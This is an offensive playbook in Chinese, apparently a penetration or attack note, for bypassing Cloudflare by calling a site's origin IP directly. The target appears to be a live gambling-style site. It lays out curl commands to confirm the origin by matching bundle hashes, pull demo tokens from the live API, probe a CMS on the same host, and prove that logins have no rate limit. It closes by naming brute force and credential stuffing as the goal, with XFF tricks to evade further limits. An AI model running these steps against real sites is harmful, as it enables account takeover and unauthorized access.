# 源站 IP 直连绕过 Cloudflare：现役源站确认 + 无限速认证面 + 同机 CMS

## 前置条件
- 目标域名走 Cloudflare；经 CF 的共享出口在短窗口内即触发 429（本例对照：6 次快速失败登录 → 429），直连源站无此限制。
- 已有疑似源站 IP。获取途径：历史前端 bundle 中的 wss://IP/... 直连地址、TLS 证书 CN 反查、被动 DNS 等（本例来自历史 bundle 泄露）。
- 执行机在平台透明代理/本地代理（utun/fake-ip）之后时，必须端到端直连：
  `unset http_proxy https_proxy all_proxy`，且 curl 加 `--noproxy '*'` 并 `--interface <物理网卡出口IP>`。
  本例出口为 192.168.2.101（按实际环境替换）。
- 无需任何凭据。

## 步骤与命令（<ORIGIN>=源站 IP，<DOMAIN>=目标域名，<IF>=本机物理出口）

1) 直连首页，判「CF 头消失」：
```bash
curl --noproxy '*' --interface <IF> -i http://<ORIGIN>/ -H 'Host: <DOMAIN>'
```
判据：HTTP 200 + `Server: nginx`，响应头**无 cf-ray、无 Server: cloudflare** → Cloudflare 被绕过。
本例：HTTP/1.1 200、Content-Length 1145、`<title>New 99 VIP</title>`、引用 `/assets/index-BD2Jmg6F.js`。

2) 双端 sha256 比对，判「是现役生产源站而非废弃旧站/镜像」（关键步骤，防误判）：
```bash
curl --noproxy '*' --interface <IF> -o origin_bundle.js \
  http://<ORIGIN>/assets/index-BD2Jmg6F.js -H 'Host: <DOMAIN>'
shasum -a 256 origin_bundle.js
# 再用 https://<DOMAIN>/assets/index-BD2Jmg6F.js（走 CF）取一份，比对 hash
```
判据：源站与 CF 边缘 bundle 的 sha256 **完全一致** → 该 IP 就是当前生产源站。
本例：461706 字节，sha256 `40ee49ce38fa78ed99257212efcba63398f6149014abcfea5c374289ca80e9ce`，与 CF 侧同值。

3) 验证现役 API 在源站可用（直连 = 完整攻击面而非静态残留）：
```bash
curl --noproxy '*' --interface <IF> -X POST \
  http://<ORIGIN>/internal/player/v1/auth/demo \
  -H 'Host: <DOMAIN>' -H 'Content-Type: application/json' -d '{}'
```
判据：`200 {"code":1000,"message":"success","data":{"access_token":"…","is_demo":true,"balance":"1000.00"}}` → 源站当场签发 demo token。

4) 同 IP 用 Host 头分流探「同机 CMS/后台」：
```bash
curl --noproxy '*' --interface <IF> \
  http://<ORIGIN>/api/site/config -H 'Host: cms.<DOMAIN>'
```
判据：`200` + `X-Powered-By: Express` + 站点配置 JSON（本例 siteTitle=99贵宾会、portalLoginRequired=false）→ CMS Express 应用与主站同机同端口，CMS 后台认证面同样可绕 CF 直打。
（对照：`/api/health` → 200；`/api/admin/settings` 无 token → 401。）

5) 验证「CF 限速层被绕过」（对照实验）：
```bash
# 连续 8 次、互不相同用户名、无间隔：
curl --noproxy '*' --interface <IF> -s -o /dev/null -w '%{http_code}\n' \
  -X POST http://<ORIGIN>/internal/player/v1/auth/login \
  -H 'Host: <DOMAIN>' -H 'Content-Type: application/json' \
  -d '{"username":"rq_<n>","password":"WrongPass123!"}'
```
判据：8/8 全部 `400 {"code":1001,"message":"账户或密码不正确~"}`，**无一次 429**；
对照组（经 CF，同场景共享出口）6 次快速失败即 429 → CF 的 WAF/防盗链/共享限速全部失效，认证面可高速尝试。

## 排除误判（必须做）
- 旧接口面：`/api/v1` 12 个旧端点（GET/POST/带 token）→ 全部 502 nginx 552B；
  旧 ws `/ws/v1` upgrade 在 80/443 与 5 个 vhost 下 → 全部 502。
- ⇒ 不要把该 IP 误判成「可利用的废弃旧站」：旧面确实死了，但 bundle hash 一致 + 现役 API 活着，它是**现役生产源站**。

## 失败时的常见原因
- bundle sha256 与 CF 边缘不一致 → 拿到的是旧站/镜像，不是现役源站，按旧站另行评估。
- 直连超时/403 → 源站配置了 CF 回源段白名单（本例源站**没有**做回源白名单才能直打）；需转找回源段或其它入口。
- 「直连成功」但其实经了代理 → 本地/透明代理会按 Host 分流制造假象，必须 `--noproxy '*' + --interface` 端到端复核。
- 直连也出现 429 → 源站自身另有限速（如 express-rate-limit），按 XFF 变换等技巧另行处理。

## 影响
主站与 CMS 后台的认证面可绕开 Cloudflare 的 WAF 规则、防盗链与共享限速，被无速率限制地直接攻击（爆破/撞库）。